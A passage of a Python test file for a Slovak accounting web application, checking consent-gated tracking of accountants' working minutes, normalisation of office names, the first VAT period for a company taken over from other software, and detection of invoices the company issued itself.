    počíta server z požiadaviek: čas medzi dvoma požiadavkami ide firme, pri ktorej bola prvá, medzera nad 10 minút blok ukončí. Ukladajú sa len minúty za
    používateľa, firmu a mesiac. Len ľudia kancelárie, len kancelárie, ktorým to správca zapol, a len kým sa vyžadujú podmienky s odsekom Čas práce na firme.
    Vidí to len správca; údaje jedného používateľa sa dajú vyviezť; mažú sa po 3 rokoch, s firmou, a zmazaný používateľ v nich neostane menom."""
    import datetime as dtm, io, zipfile
    from app import db, activity
    month = db.one("SELECT substr(CURRENT_TIMESTAMP, 1, 7) AS m")["m"]; this = dtm.date.today().isoformat()[:7]
    a = C.post("/api/v1/companies", json={"name": "Prácna skúšobná s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000765", "year": 2053}).json()["id"]
    b = C.post("/api/v1/companies", json={"name": "Tichá skúšobná s. r. o.", "vat_payer": 0, "year": 2053}).json()["id"]
    n = C.post("/api/v1/companies", json={"name": "Nezaradená skúšobná s. r. o.", "vat_payer": 0, "year": 2053}).json()["id"]
    A, B, N = f"/api/v1/c/{a}", f"/api/v1/c/{b}", f"/api/v1/c/{n}"
    assert C.patch(A, json={"office": "Kancelária Meraná"}).status_code == 200 and C.patch(B, json={"office": "Kancelária Nemeraná"}).status_code == 200
    doc = lambda kind, num, post=True: C.post(A + "/documents", json={"kind": kind, "partner": "Partner prácnosti", "ext_number": num, "date_issue": "2053-01-10", "date_tax": "2053-01-10", "post": post,
                                                                       "lines": [{"account": "518" if kind == "FP" else "602", "base": 100, "vat_code": "N23" if kind == "FP" else "V23"}]})
    assert [doc("FP", "P-1").status_code, doc("FP", "P-2").status_code, doc("FV", "V-1").status_code, doc("FP", "P-3", post=False).status_code] == [200] * 4
    assert C.post(A + "/entries", json={"date": "2053-01-15", "md": "221", "d": "311", "amount": 123}).status_code == 200
    assert C.post(A + "/vat/2053-01/close").status_code == 200
    row = lambda r, cid: next((x for x in r["rows"] if x["company_id"] == cid), None)
    clock = [1000.0]; monkeypatch.setattr(activity, "_now", lambda: clock[0])
    def later(seconds): clock[0] += seconds
    stored = lambda: {(r["user_id"], r["company_id"]): r["minutes"] for r in db.q("SELECT * FROM activity")}
    try:
        # režim jedného používateľa: objem je, čas sa nemeria a zapnúť sa nedá
        r = C.get("/api/v1/workload?month=" + month).json()
        x = row(r, a)
        assert r["month"] == month and month in r["months"] and [g["key"] for g in r["groups"]] == ["prijate", "vystavene", "banka", "pokladna", "ine"] and r["keep_months"] == 36
        assert (x["docs"]["prijate"], x["docs"]["vystavene"], x["docs_total"], x["vat"], x["minutes"], x["min_per_doc"], x["office"]) == (2, 1, 3, 1, 0, None, "Kancelária Meraná") and x["entries"] >= 7
        assert row(r, b) is None and C.get("/api/v1/workload?month=2053-13").status_code == 400 and C.get("/api/v1/workload?month=1999-01").json()["rows"] == []
        assert [(o["office"], o["companies"], o["on"], o["counting"]) for o in r["offices"] if o["office"] in ("Kancelária Meraná", "Kancelária Nemeraná")] == [("Kancelária Meraná", 1, False, False), ("Kancelária Nemeraná", 1, False, False)]
        assert r["terms"] == {"ok": False, "reason": activity.NO_TERMS, "version": None} and C.put("/api/v1/workload", json={"office": "Kancelária Meraná", "on": True}).status_code == 400
        admin, u = _with_users({"accountant": a, "junior": a, "owner": a, "readonly": a})
        acc, jun, own, ro = u["accountant"], u["junior"], u["owner"], u["readonly"]
        ids = {x["login"]: x["id"] for x in admin.get("/api/v1/users").json()}
        for role in ("accountant",):
            assert admin.put(f"/api/v1/users/{ids['u-accountant']}/companies/{b}", json={"role": role}).status_code == 200 and admin.put(f"/api/v1/users/{ids['u-accountant']}/companies/{n}", json={"role": role}).status_code == 200
        switch = lambda cl, office, on: cl.put("/api/v1/workload", json={"office": office, "on": on})
        # prehľad a prepínač len správca; bez podmienok, s podmienkami bez odseku a pre neznámu kanceláriu sa zapnúť nedá
        assert [acc.get("/api/v1/workload").status_code, own.get("/api/v1/workload").status_code, switch(acc, "Kancelária Meraná", True).status_code, acc.get("/api/v1/workload.csv?month=" + month).status_code,
                acc.get(f"/api/v1/workload/user/{ids['u-accountant']}.csv").status_code] == [403] * 5
        r = switch(admin, "Kancelária Meraná", True); assert r.status_code == 400 and r.json()["detail"] == activity.NO_TERMS
        assert admin.post("/api/v1/terms/file?filename=Podmienky.pdf", content=_terms_pdf("Podmienky používania. Cookies. Portál ukladá len to, čo je nevyhnutné.")).status_code == 200
        assert admin.put("/api/v1/terms", json={"version": "1", "effective": "2027-01-01"}).json()["active"]
        for cl in (admin, acc, jun, own, ro):
            assert cl.post("/api/v1/me/terms", json={"version": "1", "companies": []}).status_code == 200
        r = switch(admin, "Kancelária Meraná", True); assert r.status_code == 400 and r.json()["detail"] == activity.NO_PARAGRAPH
        assert admin.post("/api/v1/terms/file?filename=Podmienky.pdf", content=_terms_pdf("Podmienky používania.\nČas práce na firme. Pri účtovníkoch portál zaznamenáva, koľko minút za mesiac pracovali na ktorej firme.")).status_code == 200
        assert admin.get("/api/v1/workload").json()["terms"] == {"ok": True, "reason": None, "version": "1"}
        assert switch(admin, "Kancelária Neznáma", True).status_code == 400 and switch(admin, "", True).status_code == 400
        # vypnuté: požiadavky účtovníka sa nepočítajú
        assert acc.get(A + "/lookups").status_code == 200
        later(120); assert acc.get(A + "/lookups").status_code == 200
        activity.flush(); assert stored() == {} and activity._pend == {} and activity._last == {}
        r = switch(admin, "Kancelária Meraná", True).json()
        o = next(x for x in r["offices"] if x["office"] == "Kancelária Meraná")
        assert o["on"] and o["counting"] and o["since"] == dtm.date.today().isoformat() and o["by"] == "Správca" and not next(x for x in r["offices"] if x["office"] == "Kancelária Nemeraná")["on"]
        assert db.one("SELECT count(*) AS n FROM audit WHERE obj='activity' AND action='update'")["n"] == 1 and switch(admin, "Kancelária Meraná", True).status_code == 200
        assert db.one("SELECT count(*) AS n FROM audit WHERE obj='activity' AND action='update'")["n"] == 1                 # druhé zapnutie nič nemení
        activity._last.clear(); activity._pend.clear()
        # účtovník pri meranej firme: prvá požiadavka bloku je minúta, potom čas medzi požiadavkami; 8 minút čítania sa počíta, 11 minút (obed) nie
        g = lambda cl, base: cl.get(base + "/lookups").status_code
        assert g(acc, A) == 200                         # blok 1: +60 s
        later(8 * 60); assert g(acc, A) == 200          # +480 s čítania
        later(11 * 60); assert g(acc, A) == 200         # medzera nad 10 minút: nový blok, +60 s
        later(4 * 60); assert g(acc, B) == 200          # +240 s firme A; firma B patrí kancelárii, ktorá meranie nemá
        later(5 * 60); assert g(acc, A) == 200          # 5 minút pri nemeranej firme sa nepripíše nikomu, ani ako nový blok
        later(60); assert g(acc, N) == 200              # +60 s firme A; firma bez kancelárie sa nemeria
        later(90); assert acc.post(A + "/entries", json={"date": "2053-01-16", "md": "221", "d": "311", "amount": 1}).status_code == 200      # 90 s pri N: nič; zápis je tiež požiadavka
        later(30); assert g(acc, A) == 200              # +30 s firme A
        # klient, čítanie, kľúč API a neprihlásený sa nemerajú; účtovník - len návrhy a správca áno
        later(1); assert g(own, A) == 200 and ro.get(A + "/journal").status_code == 200 and client().get(A + "/lookups").status_code == 401
        key = admin.post("/api/v1/api-keys", json={"name": "stroj-cas", "role": "draft", "company_id": a}).json()["key"]
        assert client().get(A + "/lookups", headers={"x-api-key": key}).status_code == 200
        assert g(jun, A) == 200; later(125); assert g(jun, A) == 200                      # 60 + 125 s
        r = admin.get("/api/v1/workload?month=" + this).json()                         # správca nepracuje pri firme (cesta bez firmy): nič mu nepribudne
        x = row(r, a); uid = {p["name"]: str(p["id"]) for p in r["users"]}
        assert x["minutes"] == 18 and x["by_user"] == {uid["accountant"]: 15, uid["junior"]: 3} and row(r, b) is None and row(r, n) is None, (x, activity._pend)
        assert r["total"]["minutes"] == 18 and r["total"]["by_user"] == {uid["accountant"]: 15, uid["junior"]: 3} and [p["name"] for p in r["people"]] == ["accountant", "junior"]
        assert stored() == {(ids["u-accountant"], a): 15, (ids["u-junior"], a): 3} and all(v < 60 for v in activity._pend.values())      # zvyšné sekundy čakajú v pamäti
        # ukladá sa len mesiac: žiadny deň ani hodina, ani v histórii zmien
        assert [c["name"] for c in db.q("PRAGMA table_info(activity)")] == ["month", "user_id", "company_id", "minutes"] and {r2["month"] for r2 in db.q("SELECT month FROM activity")} == {this}
        assert db.one("SELECT count(*) AS n FROM audit WHERE obj='activity' AND action<>'update'")["n"] == 0
        if month == this:
            assert x["min_per_doc"] == 6.0
        csv = admin.get("/api/v1/workload.csv?month=" + this)
        assert csv.status_code == 200 and "pracnost-firiem-" in csv.headers["content-disposition"] and csv.text.lstrip("\ufeff").startswith("firma;ico;kancelaria;cas_spolu;accountant;junior;")
        assert any(line.startswith("Prácna skúšobná s. r. o.;") and ";Kancelária Meraná;0:18;0:15;0:03;" in line for line in csv.text.splitlines())
        # údaje jedného používateľa na požiadanie, so zápisom v histórii, kto ich vydal
        mine = admin.get(f"/api/v1/workload/user/{ids['u-accountant']}.csv")
        assert mine.status_code == 200 and mine.text.lstrip("\ufeff").splitlines() == ["pouzivatel;mesiac;firma;ico;kancelaria;minuty", f"accountant;{this};Prácna skúšobná s. r. o.;;Kancelária Meraná;15"]
        assert admin.get("/api/v1/workload/user/999999.csv").status_code == 404 and db.one("SELECT count(*) AS n FROM audit WHERE obj='activity' AND action='export' AND obj_id=?", (ids["u-accountant"],))["n"] == 1
        # podmienky prestanú platiť (nová verzia bez odseku): nepočíta sa, prepínač ostáva a prehľad to povie
        activity._last.clear(); activity._pend.clear()
        assert admin.post("/api/v1/terms/file?filename=Podmienky.pdf", content=_terms_pdf("Podmienky používania bez odseku o čase.")).status_code == 200
        assert g(acc, A) == 200; later(200); assert g(acc, A) == 200
        r = admin.get("/api/v1/workload").json(); o = next(x for x in r["offices"] if x["office"] == "Kancelária Meraná")
        assert r["terms"]["ok"] is False and r["terms"]["reason"] == activity.NO_PARAGRAPH and o["on"] and not o["counting"] and row(r, a)["minutes"] == 18 and activity._pend == {}
        assert admin.post("/api/v1/terms/file?filename=Podmienky.pdf", content=_terms_pdf("Čas  práce na firme. Portál zaznamenáva minúty.")).status_code == 200
        # čas nie je v exporte firmy; staršie než 3 roky sa mažú pri prihlásení; zmazaný používateľ v ňom neostane menom
        exp = admin.get(A + "/export/company.zip")
        assert exp.status_code == 200
        with zipfile.ZipFile(io.BytesIO(exp.content)) as z:
            assert z.namelist() and all(b'"activity"' not in z.read(nm) and "activity" not in nm for nm in z.namelist())
        old = f"{dtm.date.today().year - 3}-{dtm.date.today().month:02d}"; older = f"{dtm.date.today().year - 4}-01"
        db.run("INSERT INTO activity (month, user_id, company_id, minutes) VALUES (?, ?, ?, 7), (?, ?, ?, 9)", (old, ids["u-accountant"], a, older, ids["u-accountant"], a)); db.commit()
        assert older not in admin.get("/api/v1/workload").json()["months"] and older not in admin.get(f"/api/v1/workload/user/{ids['u-accountant']}.csv").text
        assert client().post("/api/v1/login", json={"login": "u-accountant", "password": "heslo-dlhe-123"}).status_code == 200
        assert {r2["month"] for r2 in db.q("SELECT month FROM activity")} == {this, old}
        assert admin.delete(f"/api/v1/users/{ids['u-junior']}").status_code == 200
        assert db.one("SELECT count(*) AS n FROM activity WHERE user_id=?", (ids["u-junior"],))["n"] == 0 and db.one("SELECT sum(minutes) AS m FROM activity WHERE user_id=0 AND company_id=?", (a,))["m"] == 3
        r = admin.get("/api/v1/workload").json()
        assert r["users"][-1] == {"id": 0, "name": activity.FORMER} and row(r, a)["minutes"] == 19 and {p["name"] for p in r["people"]} == {"accountant", "Správca"}      # export firmy bola práca správcu pri firme: minúta
        # vypnutie: namerané ostáva, ďalšie sa nepočíta; zmazaním firmy zmiznú aj jej minúty
        activity._last.clear(); activity._pend.clear()
        assert switch(admin, "Kancelária Meraná", False).status_code == 200
        assert g(acc, A) == 200; later(200); assert g(acc, A) == 200
        assert row(admin.get("/api/v1/workload").json(), a)["minutes"] == 19 and activity._pend == {}
        assert admin.request("DELETE", A, json={"name": "Prácna skúšobná s. r. o."}).status_code == 200
        assert db.one("SELECT count(*) AS n FROM activity")["n"] == 0
    finally:
        activity.CONFIG.unlink(missing_ok=True); activity._cfg["val"] = None; activity._last.clear(); activity._pend.clear()
        _no_users(); _terms_off()
        db.run("DELETE FROM terms_accepted"); db.run("DELETE FROM api_keys WHERE name='stroj-cas'"); db.run("DELETE FROM activity"); db.commit()


def test_office_of_a_company_has_one_spelling_is_set_at_creation_and_changed_by_the_administrator_only():
    """Účtovná kancelária firmy (app/offices.py): názov, ktorý sa od už používaného líši len medzerami, interpunkciou alebo veľkosťou písmen, sa uloží v už
    používanom tvare - pri zakladaní aj pri zmene. Kanceláriu volí ten, kto firmu zakladá (aj používateľ s právom zakladať firmy); neskôr ju mení len
    správca. Nový názov alebo tvar pre všetky firmy naraz je premenovanie: ide s ním aj prepínač merania času a súčty zmazaných firiem."""
    from app import db, activity, offices
    mk = lambda cl, name, office=None: cl.post("/api/v1/companies", json={"name": name, "year": 2054, **({"office": office} if office is not None else {})})
    office_of = lambda cid: db.one("SELECT office FROM companies WHERE id=?", (cid,))["office"]
    a = mk(C, "Tvarová prvá s. r. o.", "  Tvarová   kancelária, s. r. o. ").json()["id"]
    b = mk(C, "Tvarová druhá s. r. o.", "tvarová kancelária s.r.o.").json()["id"]
    n = mk(C, "Tvarová bez kancelárie s. r. o.").json()["id"]
    try:
        # jeden tvar: prvý zapísaný platí, ďalšie sa mu prispôsobia; prázdna kancelária ostáva prázdna (režim jedného používateľa sa nepýta)
        assert (office_of(a), office_of(b), office_of(n)) == ("Tvarová kancelária, s. r. o.", "Tvarová kancelária, s. r. o.", None)
        assert "Tvarová kancelária, s. r. o." in C.get("/api/v1/offices").json() and offices.fold("Tvarová Kancelária,s.r.o.") == offices.fold(office_of(a))
        r = C.patch(f"/api/v1/c/{n}", json={"office": "TVAROVÁ KANCELÁRIA S.R.O"}); assert r.status_code == 200 and r.json()["office"] == "Tvarová kancelária, s. r. o."
        assert C.patch(f"/api/v1/c/{n}", json={"office": "Iná tvarová kancelária"}).json()["office"] == "Iná tvarová kancelária"
        assert C.patch(f"/api/v1/c/{n}", json={"office": "  "}).json()["office"] is None
        admin, u = _with_users({"accountant": a, "junior": a, "owner": a})
        acc, own = u["accountant"], u["owner"]
        ids = {x["login"]: x["id"] for x in admin.get("/api/v1/users").json()}
        # po založení mení kanceláriu len správca; účtovník smie uložiť formulár s nezmenenou kanceláriou (aj v inom tvare toho istého názvu)
        r = acc.patch(f"/api/v1/c/{a}", json={"office": "Iná tvarová kancelária", "city": "Trnava"}); assert r.status_code == 403 and r.json()["detail"] == "Účtovnú kanceláriu firmy mení len správca"
        assert acc.patch(f"/api/v1/c/{a}", json={"office": ""}).status_code == 403 and office_of(a) == "Tvarová kancelária, s. r. o."
        r = acc.patch(f"/api/v1/c/{a}", json={"office": "tvarová kancelária s. r. o.", "city": "Trnava"}); assert r.status_code == 200 and r.json()["office"] == "Tvarová kancelária, s. r. o." and r.json()["city"] == "Trnava"
        assert admin.patch(f"/api/v1/c/{n}", json={"office": "Iná tvarová kancelária"}).json()["office"] == "Iná tvarová kancelária"
        # zoznam kancelárií: správca a ten, kto smie zakladať firmy
        assert admin.get("/api/v1/offices").status_code == 200 and [x.get("/api/v1/offices").status_code for x in (acc, own, u["junior"])] == [403] * 3
        assert admin.patch(f"/api/v1/users/{ids['u-junior']}", json={"add_companies": True}).status_code == 200
        jun = u["junior"]
        assert "Iná tvarová kancelária" in jun.get("/api/v1/offices").json()
        r = mk(jun, "Tvarová vlastná s. r. o.", "iná  tvarová kancelária"); assert r.status_code == 200
        mine = r.json()["id"]
        assert office_of(mine) == "Iná tvarová kancelária" and jun.patch(f"/api/v1/c/{mine}", json={"office": "Tvarová kancelária, s. r. o."}).status_code == 403
        # premenovanie: len správca; iný tvar toho istého názvu aj celkom nový názov, nie názov inej kancelárie
        ren = lambda cl, old, new: cl.put("/api/v1/offices", json={"from": old, "to": new})
        assert ren(acc, "Tvarová kancelária, s. r. o.", "Tvarová kancelária s. r. o.").status_code == 403
        r = ren(admin, "Tvarová kancelária, s. r. o.", "iná tvarová kancelária"); assert r.status_code == 400 and "Iná tvarová kancelária už v programe je" in r.json()["detail"]
        assert ren(admin, "Neznáma kancelária", "X").status_code == 400 and ren(admin, "Tvarová kancelária, s. r. o.", " ").status_code == 400
        assert admin.post("/api/v1/terms/file?filename=Podmienky.pdf", content=_terms_pdf("Čas práce na firme. Portál zaznamenáva minúty.")).status_code == 200
        assert admin.put("/api/v1/terms", json={"version": "1"}).json()["active"]
        for cl in (admin, acc):
            assert cl.post("/api/v1/me/terms", json={"version": "1", "companies": []}).status_code == 200
        assert admin.put("/api/v1/workload", json={"office": "Tvarová kancelária, s. r. o.", "on": True}).status_code == 200
        r = ren(admin, "Tvarová kancelária, s. r. o.", "Tvarová kancelária s. r. o."); assert r.status_code == 200 and r.json() == {"office": "Tvarová kancelária s. r. o.", "companies": 2, "changed": 2}
        assert (office_of(a), office_of(b)) == ("Tvarová kancelária s. r. o.",) * 2 and activity.config() == {"Tvarová kancelária s. r. o.": activity.config()["Tvarová kancelária s. r. o."]}
        assert activity.config()["Tvarová kancelária s. r. o."]["on"] is True and db.one("SELECT count(*) AS n FROM audit WHERE obj='office' AND action='update'")["n"] == 1
        r = ren(admin, "Tvarová kancelária s. r. o.", "Premenovaná kancelária a. s."); assert r.status_code == 200 and r.json()["changed"] == 2
        assert office_of(a) == "Premenovaná kancelária a. s." and list(activity.config()) == ["Premenovaná kancelária a. s."] and "Tvarová kancelária s. r. o." not in admin.get("/api/v1/offices").json()
        assert next(o for o in admin.get("/api/v1/workload").json()["offices"] if o["office"] == "Premenovaná kancelária a. s.")["on"] is True
    finally:
        activity.CONFIG.unlink(missing_ok=True); activity._cfg["val"] = None; activity._last.clear(); activity._pend.clear()
        _no_users(); _terms_off()
        db.run("DELETE FROM terms_accepted"); db.run("DELETE FROM activity"); db.run("UPDATE companies SET office=NULL WHERE name LIKE 'Tvarová %'"); db.commit()


def test_vat_of_a_company_taken_over_starts_with_the_first_year_kept_in_the_program():
    """Firma prevzatá z iného softvéru (rok firmy 2027, bez zámku DPH, nič zaúčtované pred rokom) nemá v programe obdobia DPH roka 2026 - tie sú podané
    z pôvodného softvéru. vat.next_period preto bez zámku začína prvým obdobím prvého roka v programe, pri mesačnom aj štvrťročnom platiteľovi, a Moje firmy
    nehlásia podané priznania ako zmeškané. Firma, ktorú program vedie aj v skorších rokoch, a firma so zámkom DPH sa nemenia."""
    import datetime as dtm
    from app import db, vat
    mk = lambda name, period, year: C.post("/api/v1/companies", json={"name": name, "vat_payer": 1, "ic_dph": "SK2020000776", "vat_period": period, "year": year}).json()["id"]
    co = lambda cid: db.one("SELECT * FROM companies WHERE id=?", (cid,))
    m, q = mk("Prevzatá mesačná s. r. o.", "M", 2027), mk("Prevzatá štvrťročná s. r. o.", "Q", 2027)
    # pred prvým rokom a v jeho prvom období: prvé obdobie roka 2027, nie posledné skončené obdobie 2026
    for today in ("2026-12-28", "2027-01-02", "2027-01-26", "2027-01-31"):
        assert (vat.next_period(co(m), today), vat.next_period(co(q), today)) == ("2027-01", "2027-Q1"), today
    # od prvého skončeného obdobia ako doteraz: posledné skončené obdobie
    assert [vat.next_period(co(m), t) for t in ("2027-02-01", "2027-02-25", "2027-03-03", "2027-04-10", "2028-01-10")] == ["2027-01", "2027-01", "2027-02", "2027-03", "2027-12"]
    assert [vat.next_period(co(q), t) for t in ("2027-02-10", "2027-03-31", "2027-04-01", "2027-07-05", "2028-01-10")] == ["2027-Q1", "2027-Q1", "2027-Q1", "2027-Q2", "2027-Q4"]
    assert vat.due_date("2027-01") == "2027-02-25" and vat.period_bounds("2027-Q1")[1] == "2027-03-31"
    # počiatočné stavy k 1. 1. 2027 na tom nič nemenia (prvý rok je naďalej 2027)
    M = f"/api/v1/c/{m}"
    assert C.post(M + "/entries", json={"date": "2027-01-01", "md": "221", "d": "701", "amount": 1000, "kind": "PS"}).status_code == 200
    assert vat.next_period(co(m), "2026-12-28") == "2027-01" and vat.next_period(co(m), "2027-03-03") == "2027-02"
    # zámok DPH rozhoduje ako doteraz; firma, ktorú program vedie aj pred rokom firmy (zápis v 2026), má obdobia 2026
    db.run("UPDATE companies SET vat_locked_until='2027-02-28' WHERE id=?", (m,)); db.commit()
    assert vat.next_period(co(m), "2026-12-28") == "2027-03" and vat.next_period(co(m), "2027-03-03") == "2027-03"
    old = mk("Vedená aj vlani s. r. o.", "Q", 2027)
    assert C.patch(f"/api/v1/c/{old}", json={"year": 2026}).status_code == 200
    assert C.post(f"/api/v1/c/{old}/entries", json={"date": "2026-11-15", "md": "221", "d": "311", "amount": 50}).status_code == 200
    assert C.patch(f"/api/v1/c/{old}", json={"year": 2027}).status_code == 200
    assert vat.next_period(co(old), "2026-12-28") == "2026-Q3" and vat.next_period(co(old), "2027-01-15") == "2026-Q4"
    # Moje firmy v ktorýkoľvek deň: firma s prvým rokom až budúci rok nemá nič zmeškané
    nxt = dtm.date.today().year + 1
    f = mk("Prevzatá o rok s. r. o.", "Q", nxt)
    v = {r["id"]: r for r in C.get("/api/v1/overview").json()}[f]["vat"]
    assert v["period"] == f"{nxt}-Q1" and v["ended"] is False and v["due"].startswith(f"{nxt}-04-2")


def test_invoice_issued_by_the_company_outside_the_program_is_never_proposed_as_a_cost(tmp_path, monkeypatch):
    """Faktúra, ktorú firma vystavila mimo programu a prišla poštou alebo nahratím:
    1. bez modelu program podľa označení Dodávateľ / Odberateľ pri číslach a podľa účtu na úhradu určí, kto ju vystavil; keď to isté nie je,
       pýta sa - náklad z faktúry, ktorú firma mohla vystaviť, nenavrhne nikdy,
    2. vystavená faktúra dostane návrh 311 / 60x a 343 so základmi podľa sadzieb, odberateľom ako partnerom, vlastným číslom a prílohou,
    3. z náhľadu dokladu v schránke sa dá zaevidovať ako vystavená s prečítanými údajmi,
    4. neberie číslo z radu faktúr programu (rad FVX) a neponúka sa na odoslanie cez poštára."""
    import hashlib
    import importlib.util
    from app import db, intake, ledger, reader
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(smp)
    me = {"name": "Vlastné Faktúry s. r. o.", "addr": "Výstavná 1, 811 01 Bratislava", "ico": "99777001", "dic": "2099777001", "ic_dph": "SK2099777001", "iban": "SK8975000000000012345671"}
    cid = C.post("/api/v1/companies", json={**{k: me[k] for k in ("name", "ico", "dic", "ic_dph", "iban")}, "vat_payer": 1, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    company = db.one("SELECT * FROM companies WHERE id=?", (cid,))
    up = lambda n, data: C.post(V + f"/inbox?filename={n}&kind=FP", content=data).json()
    read = lambda d, q="": C.post(V + f"/documents/{d['id']}/read?wait=1{q}").json()
    doc = lambda i: C.get(V + f"/documents/{i}").json()
    odb = {"name": "Ateliér Kocka, s. r. o.", "addr": "Kupecká 3, 917 01 Trnava", "ico": "99777002", "dic": "2099777002", "ic_dph": "SK2099777002"}
    dod = {"name": "Papiernictvo Vzor, s. r. o.", "addr": "Obchodná 12, 811 06 Bratislava", "ico": "99777003", "dic": "2099777003", "ic_dph": "SK2099777003", "iban": "SK1502000000001000000031"}
    two = [("Projekt interiéru", 1000.0, 23), ("Odborné knihy", 200.0, 5)]
    costs = lambda d: [e for e in d["entries"] if e["md"][:1] in ("5", "0", "1") or e["d"][:3] == "321" or (e["md"][:3] == "343" and e["d"][:3] != "311")]
    try:
        # ---- 1. kto doklad vystavil, len z textu (bez databázy)
        role = lambda text, **kw: reader.party_role(text, company, **kw)["role"]
        head = lambda who: f"{who['name']}\nIČO: {who['ico']}\nDIČ: {who['dic']}\nIČ DPH: {who['ic_dph']}"
        assert role(f"Faktúra č. 1\nDodávateľ\n{head(me)}\nOdberateľ\n{head(odb)}\nK úhrade: 10,00 EUR") == "supplier"            # bloky pod sebou
        assert role(f"Faktúra č. 1\nDodávateľ\n{head(dod)}\nOdberateľ\n{head(me)}\nK úhrade: 10,00 EUR") == "customer"
        side = lambda a, b: f"Faktúra č. 1\nDodávateľ: Odberateľ:\n{a['name']} {b['name']}\nIČO: {a['ico']} IČO: {b['ico']}\nIČ DPH: {a['ic_dph']} IČ DPH: {b['ic_dph']}\nK úhrade: 10,00 EUR"
        assert role(side(me, odb)) == "supplier" and role(side(dod, me)) == "customer"                                              # bloky vedľa seba
        assert role(f"Invoice 7\nSeller\n{head(me)}\nBill to\n{head(odb)}") == "supplier" and role(f"Invoice 7\nSupplier\n{head(dod)}\nCustomer\n{head(me)}") == "customer"
        # odberateľ pod označením, dodávateľ len v hlavičke bez označenia; a pätička s údajmi dodávateľa na konci nič nemení
        assert role(f"{head(me)}\nFaktúra č. 1\nOdberateľ\n{head(odb)}") == "supplier" and role(f"Faktúra č. 1\nDodávateľ\n{head(me)}\nOdberateľ\n{head(odb)}\nSpolu 10,00\n{head(me)}") == "supplier"
        bare = f"Faktúra č. 1\n{head(me)}\n{head(odb)}\nIBAN: {me['iban']}\nK úhrade: 10,00 EUR"                                    # bez označení rozhodne účet na úhradu
        assert role(bare) == "unknown" and role(bare, own_ibans={me["iban"]}) == "supplier" and role(bare.replace(me["iban"], dod["iban"]), other_ibans={dod["iban"]}) == "customer"
        clash = f"Faktúra č. 1\nDodávateľ\n{head(dod)}\nOdberateľ\n{head(me)}\nIBAN: SK89 7500 0000 0000 1234 5671"                  # označenie hovorí prijatá, účet na úhradu je náš
        assert role(clash, own_ibans={me["iban"]}) == "unknown" and role("Faktúra č. 1\nDodávateľ\n" + head(dod)) is None
        # bloky vedľa seba a odberateľ bez čísel (občan): označenia nerozhodnú, nikdy z toho nie je prijatá faktúra; rozhodne až vlastný účet
        citizen = f"Faktúra č. 1\nDodávateľ: Odberateľ:\n{me['name']} Ján Novák\nIČO: {me['ico']}\nIČ DPH: {me['ic_dph']}\nIBAN: {me['iban']}\nK úhrade: 10,00 EUR"
        assert role(citizen) == "unknown" and role(citizen, own_ibans={me["iban"]}) == "supplier"
        inline = lambda a, b: f"Faktúra č. 1\nDodávateľ: {a['name']}   Odberateľ: {b['name']}\nIČO: {a['ico']}   IČO: {b['ico']}\nIČ DPH: {a['ic_dph']}   IČ DPH: {b['ic_dph']}"
        assert role(inline(me, odb)) == "supplier" and role(inline(dod, me)) == "customer"                                           # označenie s názvom na jednom riadku, čísla pod nimi
        assert role(f"{head(me)}\nCustomer number: 55\n{head(odb)}") == "unknown" and role(f"{head(dod)}\nBilled to\n{head(me)}") == "customer"
        assert reader.ibans_in("IBAN: SK89 7500 0000 0000 1234 5671 BIC: CEKOSKBX\nSK0000000000000000000000") == ["SK8975000000000012345671"]
        assert reader.vat_recap("Projekt 5 100,00 23 23,00 123,00", 123.0) == [{"name": "", "base": 100.0, "rate": 23, "vat": 23.0}] and reader.vat_recap("Služba 500,00 0 0,00 500,00", 500.0)[0]["rate"] == 0
        assert reader.vat_recap("Projekt 1 000,00 23 230,00 1 230,00\nKnihy 200,00 5 10,00 210,00\nK úhrade 1 440,00", 1440.0) == [{"name": "", "base": 1000.0, "rate": 23, "vat": 230.0}, {"name": "", "base": 200.0, "rate": 5, "vat": 10.0}]
        assert reader.vat_recap("Základ 23 % 1 000,00 230,00\nZáklad 5 % 200,00 10,00", 1440.0)[0]["base"] == 1000.0 and reader.vat_recap("Položka 100,00 23 23,00", 500.0) == []
        # ---- 2. bez modelu: vlastná faktúra s dvoma sadzbami je návrh vystavenej faktúry, nie náklad
        assert C.get(V + "/ai").json()["ai_read"] is False
        own = smp.invoice("Faktúra", "2026007", me, odb, "2026-12-10", "2026-12-24", two, "2026007")
        u = up("faktura_2026007.pdf", own)
        assert u["kind"] == "FP" and u["number"].startswith("FP2026-")
        r = read(u)["documents"][0]
        d = doc(r["id"])
        assert r["decision"] == "issue" and r["id"] == u["id"] and d["kind"] == "FV" and d["status"] == "proposed" and d["number"] == "FVX2026-0001" and d["ext_number"] == "2026007"
        assert d["partner"] == "Ateliér Kocka, s. r. o." and d["vs"] == "2026007" and (d["date_issue"], d["date_due"], d["total"]) == ("2026-12-10", "2026-12-24", 1440.0)
        assert d["meta"]["external"] is True and d["meta"]["read"]["decision"] == "issue" and d["file_name"] == "faktura_2026007.pdf" and C.get(V + f"/documents/{d['id']}/file").status_code == 200
        assert sorted((e["md"], e["d"], e["amount"], e["vat_code"]) for e in d["entries"]) == [("311", "343", 10.0, "V5"), ("311", "343", 230.0, "V23"), ("311", "602", 200.0, "V5"), ("311", "602", 1000.0, "V23")]
        assert not costs(d) and all(e["status"] == "draft" for e in d["entries"]) and "vystavená firmou mimo programu" in d["ai_note"] and d["ai_note"].startswith("[program (text PDF)]")
        p = db.one("SELECT ico, ic_dph FROM partners WHERE id=?", (d["partner_id"],))
        assert (p["ico"], p["ic_dph"]) == ("99777002", "SK2099777002")
        # 4. rad faktúr programu ostal nedotknutý, cez poštára sa neponúka ani neodíde, PDF ani Peppol XML sa z nej nerobí
        ser = {x["kind"]: x for x in C.get(V + "/series").json()}
        assert ser["FV"]["next"].endswith("-0001") and ser["FVX"]["next"] == f"FVX{__import__('datetime').date.today().year}-" + ("0002" if __import__('datetime').date.today().year == 2026 else "0001") and ser["FVX"]["name"] == "Vystavená faktúra mimo programu"
        assert C.post(V + f"/documents/{d['id']}/post", json={"force": True}).json()["status"] == "posted"
        d = doc(d["id"])
        assert d["ipostar"].get("draft") is True and d["number"] == "FVX2026-0001"
        for path, code in ((f"/documents/{d['id']}/ipostar", 400), (f"/documents/{d['id']}/ipostar/manual", 400)):
            x = C.post(V + path, json={"reason": "skúška"})
            assert x.status_code == code and ("mimo programu" in x.json()["detail"] or "číslom z radu" in x.json()["detail"]), x.text
